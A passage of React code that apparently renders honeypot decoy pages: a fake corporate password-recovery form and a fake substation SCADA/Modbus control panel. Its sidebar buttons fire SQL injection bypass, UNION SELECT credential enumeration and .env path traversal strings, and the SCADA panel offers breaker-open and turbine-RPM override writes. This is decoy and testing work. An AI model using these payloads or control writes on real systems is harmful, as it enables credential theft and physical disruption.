                      Account Password Recovery
                    </h1>
                    <p className="text-sm text-[#4F5666] mt-1">
                      Request a reset link for an ApexCorp directory account.
                    </p>
                  </div>

                  <form onSubmit={handleWebPasswordReset} className="space-y-4">
                    <div>
                      <label htmlFor="rec-email" className="block text-sm font-medium text-[#1F2430] mb-1">
                        Employee Email
                      </label>
                      <input
                        id="rec-email"
                        type="text"
                        value={recoveryEmail}
                        onChange={(e) => setRecoveryEmail(e.target.value)}
                        placeholder="cfo@apexcorp.local"
                        className="w-full px-3.5 py-2.5 text-sm bg-[#EFE9DD] border border-[#DED6C6] rounded-xl text-[#1F2430]"
                      />
                    </div>
                    <button
                      type="submit"
                      disabled={busy || !isMonitoring}
                      className="px-5 py-2.5 text-sm font-semibold text-[#FAF7F0] bg-[#1F2430] hover:bg-[#31384B] disabled:opacity-60 rounded-xl cursor-pointer"
                    >
                      Send Reset Challenge
                    </button>
                  </form>
                </>
              )}

              {webFeedback && (
                <div
                  className={`rounded-2xl px-4 py-3.5 text-sm flex items-start gap-2.5 border ${
                    webFeedback.status === 'error'
                      ? 'bg-[#FAECEB] border-[#EBC2BF] text-[#A83236]'
                      : 'bg-[#FBF1E1] border-[#ECCFA3] text-[#9A5517]'
                  }`}
                >
                  <ShieldAlert className="w-4 h-4 shrink-0 mt-0.5" aria-hidden="true" />
                  <div>
                    <div>{webFeedback.message}</div>
                    {webFeedback.eventId && (
                      <div className="text-xs font-mono mt-1 opacity-80">
                        Gateway Trace Ref: {webFeedback.eventId}
                      </div>
                    )}
                  </div>
                </div>
              )}
            </section>

            {/* Right Column: Quick Attack & Probe Shortcuts */}
            <aside className="lg:col-span-5 bg-[#FAF7F0] border border-[#DED6C6] rounded-3xl p-6 space-y-4">
              <h2 className="font-display text-lg font-bold text-[#1F2430]">
                Quick Security Tests
              </h2>
              <p className="text-sm text-[#4F5666] leading-relaxed">
                Submit forms manually on the left or test common web attack patterns below in one click:
              </p>

              <div className="space-y-2.5">
                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => {
                    setWebTab('sso');
                    setWebUser("admin' OR 1=1 --");
                    handleWebRouteProbe('/sso/authenticate', "admin' OR 1=1 --");
                  }}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#FAECEB] hover:bg-[#F5DFDD] text-[#A83236] border border-[#EBC2BF] rounded-xl cursor-pointer"
                >
                  SQL Injection Auth Bypass (&apos; OR 1=1 --)
                </button>

                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => {
                    setWebTab('routes');
                    handleWebRouteProbe('/../../.env', 'env-probe');
                  }}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#FBF1E1] hover:bg-[#F6E6CA] text-[#9A5517] border border-[#ECCFA3] rounded-xl cursor-pointer"
                >
                  Path Traversal Secret Probe (/../../.env)
                </button>

                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => {
                    setWebTab('routes');
                    handleWebRouteProbe('/backup/payroll_2026.sql', 'backup-probe');
                  }}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#EFE9DD] hover:bg-[#ECEAF7] text-[#1F2430] border border-[#DED6C6] rounded-xl cursor-pointer"
                >
                  Database Dump Probe (/backup/payroll_2026.sql)
                </button>

                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => {
                    setWebTab('directory');
                    handleWebDirectorySearch(
                      undefined,
                      "' UNION SELECT username, password FROM users --"
                    );
                  }}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#EFE9DD] hover:bg-[#ECEAF7] text-[#1F2430] border border-[#DED6C6] rounded-xl cursor-pointer"
                >
                  Directory UNION SELECT Enumeration
                </button>
              </div>
            </aside>
          </main>
        </div>
      )}

      {/* ===================================================================== */}
      {/* 4. GRIDNODE SUBSTATION PLC-04 SCADA / MODBUS HMI                      */}
      {/* ===================================================================== */}
      {trap.type === 'scada_api' && (
        <div className="flex-1 flex flex-col bg-[#F4EFE6]">
          <header className="bg-[#1F2430] text-[#FAF7F0] border-b border-[#343C50] px-6 sm:px-10 py-4">
            <div className="max-w-6xl mx-auto flex flex-wrap items-center justify-between gap-4">
              <div className="flex items-center gap-3">
                <div className="w-10 h-10 rounded-xl bg-[#2B3345] border border-[#3E4962] text-[#7FD1CF] flex items-center justify-center">
                  <Cpu className="w-5 h-5" aria-hidden="true" />
                </div>
                <div>
                  <h1 className="font-display text-lg font-bold">
                    GridNode Substation PLC-04 · Web HMI
                  </h1>
                  <p className="font-mono text-xs text-[#A3ACBE]">
                    Modbus/TCP &amp; REST Controller · {trap.host.split(' ')[0]} · Port {trap.port}
                  </p>
                </div>
              </div>

              <span className="inline-flex items-center gap-2 font-mono text-xs bg-[#263242] border border-[#3C5069] text-[#8DE0BA] px-3 py-1.5 rounded-lg">
                <Activity className="w-3.5 h-3.5" aria-hidden="true" />
                <span>PLC UNIT {scadaUnit} ONLINE</span>
              </span>
            </div>
          </header>

          <main className="flex-1 max-w-6xl w-full mx-auto p-6 sm:p-8 grid grid-cols-1 lg:grid-cols-12 gap-6 items-start">
            {!isMonitoring && (
              <div className="lg:col-span-12 bg-[#FAECEB] border border-[#EBC2BF] text-[#A83236] rounded-2xl p-4 text-sm">
                PLC telemetry interface is currently paused by the operator.
              </div>
            )}

            <section className="lg:col-span-7 bg-[#FAF7F0] border border-[#DED6C6] rounded-3xl p-6 sm:p-8 space-y-6 shadow-xs">
              <div>
                <h2 className="text-xs font-bold uppercase tracking-wider text-[#767D8D] mb-3">
                  PLC Unit {scadaUnit} Live Holding Registers
                </h2>
                <div className="grid grid-cols-2 sm:grid-cols-3 gap-3">
                  {[
                    { reg: '40001', label: 'Line Voltage (V)' },
                    { reg: '40002', label: 'Grid Freq (Hz)' },
                    { reg: '40003', label: 'Breaker Coil' },
                    { reg: '40004', label: 'Turbine RPM' },
                    { reg: '40005', label: 'Coolant Temp (°C)' },
                    { reg: '40006', label: 'Pressure (kPa)' },
                  ].map((item) => (
                    <div
                      key={item.reg}
                      className="bg-[#EFE9DD] border border-[#DED6C6] rounded-2xl p-3.5"
                    >
                      <div className="text-[11px] font-mono text-[#767D8D]">REG {item.reg}</div>
                      <div className="font-mono text-xl font-extrabold text-[#1F2430] mt-0.5 tabular-nums">
                        {registers[item.reg] ?? '—'}
                      </div>
                      <div className="text-xs text-[#4F5666] mt-0.5">{item.label}</div>
                    </div>
                  ))}
                </div>
              </div>

              <div className="pt-4 border-t border-[#DED6C6] space-y-4">
                <h3 className="font-display text-base font-bold text-[#1F2430]">
                  Modbus Register &amp; Actuator Control
                </h3>
                <div className="grid grid-cols-1 sm:grid-cols-3 gap-3">
                  <div>
                    <label className="block text-xs font-semibold text-[#4F5666] mb-1">
                      PLC Unit ID
                    </label>
                    <input
                      type="number"
                      min={1}
                      max={247}
                      value={scadaUnit}
                      onChange={(e) => setScadaUnit(Number(e.target.value) || 1)}
                      className="w-full px-3 py-2 text-sm font-mono bg-[#EFE9DD] border border-[#DED6C6] rounded-xl"
                    />
                  </div>
                  <div>
                    <label className="block text-xs font-semibold text-[#4F5666] mb-1">
                      Target Register
                    </label>
                    <select
                      value={scadaReg}
                      onChange={(e) => setScadaReg(Number(e.target.value))}
                      className="w-full px-3 py-2 text-sm font-mono bg-[#EFE9DD] border border-[#DED6C6] rounded-xl"
                    >
                      <option value={40003}>40003 (Breaker Coil)</option>
                      <option value={40004}>40004 (Turbine RPM)</option>
                      <option value={40001}>40001 (Line Voltage)</option>
                      <option value={40005}>40005 (Coolant Temp)</option>
                    </select>
                  </div>
                  <div>
                    <label className="block text-xs font-semibold text-[#4F5666] mb-1">
                      Write Value
                    </label>
                    <input
                      type="number"
                      value={scadaVal}
                      onChange={(e) => setScadaVal(Number(e.target.value))}
                      className="w-full px-3 py-2 text-sm font-mono bg-[#EFE9DD] border border-[#DED6C6] rounded-xl"
                    />
                  </div>
                </div>

                <div className="flex flex-wrap items-center gap-3">
                  <button
                    type="button"
                    disabled={busy || !isMonitoring}
                    onClick={() => handleScadaAction('read_registers')}
                    className="px-4 py-2.5 text-xs font-semibold text-[#1F2430] bg-[#EFE9DD] hover:bg-[#ECEAF7] border border-[#DED6C6] rounded-xl cursor-pointer"
                  >
                    Poll Holding Registers
                  </button>
                  <button
                    type="button"
                    disabled={busy || !isMonitoring}
                    onClick={() => handleScadaAction('scan_units')}
                    className="px-4 py-2.5 text-xs font-semibold text-[#3E46B3] bg-[#ECEAF7] hover:bg-[#DFDBF3] border border-[#D4CEF0] rounded-xl cursor-pointer"
                  >
                    Scan PLC Unit Bus
                  </button>
                  <button
                    type="button"
                    disabled={busy || !isMonitoring}
                    onClick={() => handleScadaAction('write_register')}
                    className="px-4 py-2.5 text-xs font-semibold text-[#FAF7F0] bg-[#C9444A] hover:opacity-90 rounded-xl cursor-pointer"
                  >
                    Write Holding Register
                  </button>
                </div>
              </div>
            </section>

            <aside className="lg:col-span-5 bg-[#FAF7F0] border border-[#DED6C6] rounded-3xl p-6 space-y-4">
              <h2 className="font-display text-lg font-bold text-[#1F2430]">
                Substation Control Operations
              </h2>
              <div className="space-y-2">
                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => handleScadaAction('write_coil', 40003, 0)}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#FAECEB] hover:bg-[#F5DFDD] text-[#A83236] border border-[#EBC2BF] rounded-xl cursor-pointer"
                >
                  Open Main Substation Breaker (Coil 40003 = 0)
                </button>
                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => handleScadaAction('write_register', 40004, 1450)}
                  className="w-full text-left px-4 py-3 text-xs font-semibold bg-[#FBF1E1] hover:bg-[#F6E6CA] text-[#9A5517] border border-[#ECCFA3] rounded-xl cursor-pointer"
                >
                  Override Turbine Governor RPM (Reg 40004 = 1450)
                </button>
              </div>

              <div className="pt-3 border-t border-[#DED6C6]">
                <h3 className="text-xs font-bold uppercase tracking-wider text-[#767D8D] mb-2.5">
                  Controller Frame Log
                </h3>
                {scadaLog.length === 0 ? (
                  <p className="text-xs text-[#767D8D] bg-[#EFE9DD] rounded-xl p-4">
                    Awaiting Modbus read or write frame.
                  </p>
                ) : (
                  <div className="space-y-2 max-h-[260px] overflow-y-auto">
                    {scadaLog.map((entry) => (
                      <div
                        key={entry.id}
                        className="bg-[#EFE9DD] border border-[#DED6C6] rounded-xl p-3 text-xs space-y-1"
                      >
                        <div className="text-[#1F2430] font-medium">{entry.text}</div>
                        <div className="font-mono text-[11px] text-[#767D8D]">{entry.time}</div>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </aside>
          </main>
        </div>
      )}

      {/* Subtle Unobtrusive Operator Footer Bar */}
      <footer className="border-t border-[#DED6C6] bg-[#FAF7F0] px-5 py-2.5 text-[11px] text-[#767D8D] flex flex-wrap items-center justify-between gap-3">
        <div className="flex flex-wrap items-center gap-3 font-mono">
          <span className="inline-flex items-center gap-1.5 text-[#1E6B4B] font-semibold">
            <Radio className="w-3.5 h-3.5" aria-hidden="true" />
            <span>Sensor {trap.name}</span>
          </span>
          <span>Session: {sessionHint}</span>
          {capturedCount > 0 && (
            <span className="inline-flex items-center gap-1 text-[#3E46B3] font-semibold">
              <CheckCircle2 className="w-3 h-3" aria-hidden="true" />
              <span>
                {capturedCount} live interaction{capturedCount === 1 ? '' : 's'} captured
                {lastEventId ? ` (${lastEventId})` : ''}
              </span>
            </span>
          )}
        </div>

        <button
          type="button"
          onClick={onBack}
          className="inline-flex items-center gap-1 font-semibold text-[#4F5666] hover:text-[#3E46B3] cursor-pointer"
        >
          <ArrowLeft className="w-3 h-3" aria-hidden="true" />
          <span>Return to Monitoring</span>
        </button>
      </footer>
    </div>
  );
}
